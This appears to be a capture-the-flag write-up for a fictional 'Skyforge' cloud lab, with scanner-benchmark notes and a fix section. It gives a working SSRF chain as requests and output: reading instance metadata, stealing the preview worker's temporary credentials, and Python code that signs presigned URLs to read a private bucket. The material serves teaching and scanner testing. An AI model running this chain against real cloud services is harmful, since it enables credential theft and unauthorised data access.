# Skyforge: link preview — writeup

**Spoilers.** Unlocked after a solve or by an instructor.

## 1. The preview fetches anything (`metadata`)

`POST /preview` (form field or JSON `url`) makes the *server* fetch the URL and shows the page text it got
back. Nothing stops it from fetching addresses that only the server can reach. The help page tells you what
lives there: "the instance metadata service at `http://metadata.skyforge.internal/latest/`… only answers
from inside Skyforge Cloud".

```
POST /preview   {"url": "http://metadata.skyforge.internal/latest/"}
→ meta-data/  user-data
POST /preview   {"url": "http://metadata.skyforge.internal/latest/user-data"}
→ #cloud-config … SKY_STORAGE_ENDPOINT=http://storage.skyforge.internal
                 SKY_ASSET_BUCKET=public-assets  SKY_BACKUP_BUCKET=skyforge-backups
                 SKY_BOOTSTRAP_SECRET=IAV{…}
```

## 2. A public bucket (`public-bucket`)

User-data names the object store and two buckets. `public-assets` lists without credentials:

```
POST /preview   {"url": "http://storage.skyforge.internal/public-assets/"}
→ <ListBucketResult> … <Key>drafts/2027-pricing-review.txt</Key> …
POST /preview   {"url": "http://storage.skyforge.internal/public-assets/drafts/2027-pricing-review.txt"}
→ DRAFT - not for publication … Review reference: IAV{…}
```

`skyforge-backups` answers `AccessDenied: This bucket is private: use a presigned URL`.

## 3. The server's own credentials (`private-object`)

The metadata service hands out the preview worker's temporary credentials to any plain GET:

```
POST /preview   {"url": "http://metadata.skyforge.internal/latest/meta-data/iam/security-credentials/"}
→ skyforge-preview-role
POST /preview   {"url": "http://metadata.skyforge.internal/latest/meta-data/iam/security-credentials/skyforge-preview-role"}
→ {"AccessKeyId": "SKYT…", "SecretAccessKey": "…", "Token": "…", "Expiration": "…"}
```

The preview can only send GETs, but the help page explains presigned URLs, which carry the signature in the
query string. Sign `GET\n/skyforge-backups/\n<expires>` with the secret key:

```python
import hashlib, hmac, time
expires = str(int(time.time()) + 600)
sig = hmac.new(secret.encode(), f"GET\n/skyforge-backups/\n{expires}".encode(), hashlib.sha256).hexdigest()
url = ("http://storage.skyforge.internal/skyforge-backups/?X-Sky-Credential=" + key_id +
       "&X-Sky-Security-Token=" + token + "&X-Sky-Expires=" + expires + "&X-Sky-Signature=" + sig)
```

Preview that URL to list the bucket, then sign `/skyforge-backups/ops/break-glass.txt` the same way and
preview it: the break-glass code is the flag.

## For scanner benchmarks

- The SSRF is **in-band**: the preview card shows the fetched body. A scanner proves it by having the
  preview fetch an internal URL it can name and recognising the content: loopback
  (`http://127.0.0.1:8080/healthz`), the app itself (`http://web:8080/`), or the metadata hostname from
  `/help`.
- The metadata service is **not** on `169.254.169.254` (decision D1-8). Generic cloud-metadata payloads get
  a connection error in the card, not metadata, so a scanner that only knows that address finds the SSRF
  only through the error text or a loopback probe.
- Blind and out-of-band SSRF detection (a callback to a scanner-controlled host) can't work yet: the lab has
  no egress, and the callback catcher arrives in Phase 2.
- `metadata` and `storage` are reachable only through the preview (the attack box stays on the `default`
  network), so their findings need the scanner to chain the SSRF with the hostnames above.

## The decoy

`POST /api/webhook-test` also takes a URL, but only `https://hooks.skyforge.example/…` or
`https://hooks.eu.skyforge.example/…` (no user-info, port 443 only). It then resolves the host and refuses
anything that isn't a public address, and it never returns the response body. Internal targets never get a
request, so reporting SSRF there is a false positive.

## Fix (the patched control)

Each step is closed on its own, as it should be in production:

- **The fetcher** resolves the host first and refuses any address that isn't public (private, loopback,
  link-local, reserved), and doesn't follow redirects (a redirect could point back inside). Production code
  should also connect to the address it checked, so a second DNS answer can't differ (DNS rebinding).
- **The metadata service** needs a session token from `PUT /latest/api/token` in an
  `X-Skyforge-Metadata-Token` header on every GET, and refuses to issue tokens to requests carrying
  `X-Forwarded-For`. A GET-only fetcher can do neither.
- **The bucket policy**: `public-assets` needs a signed request like every other bucket.
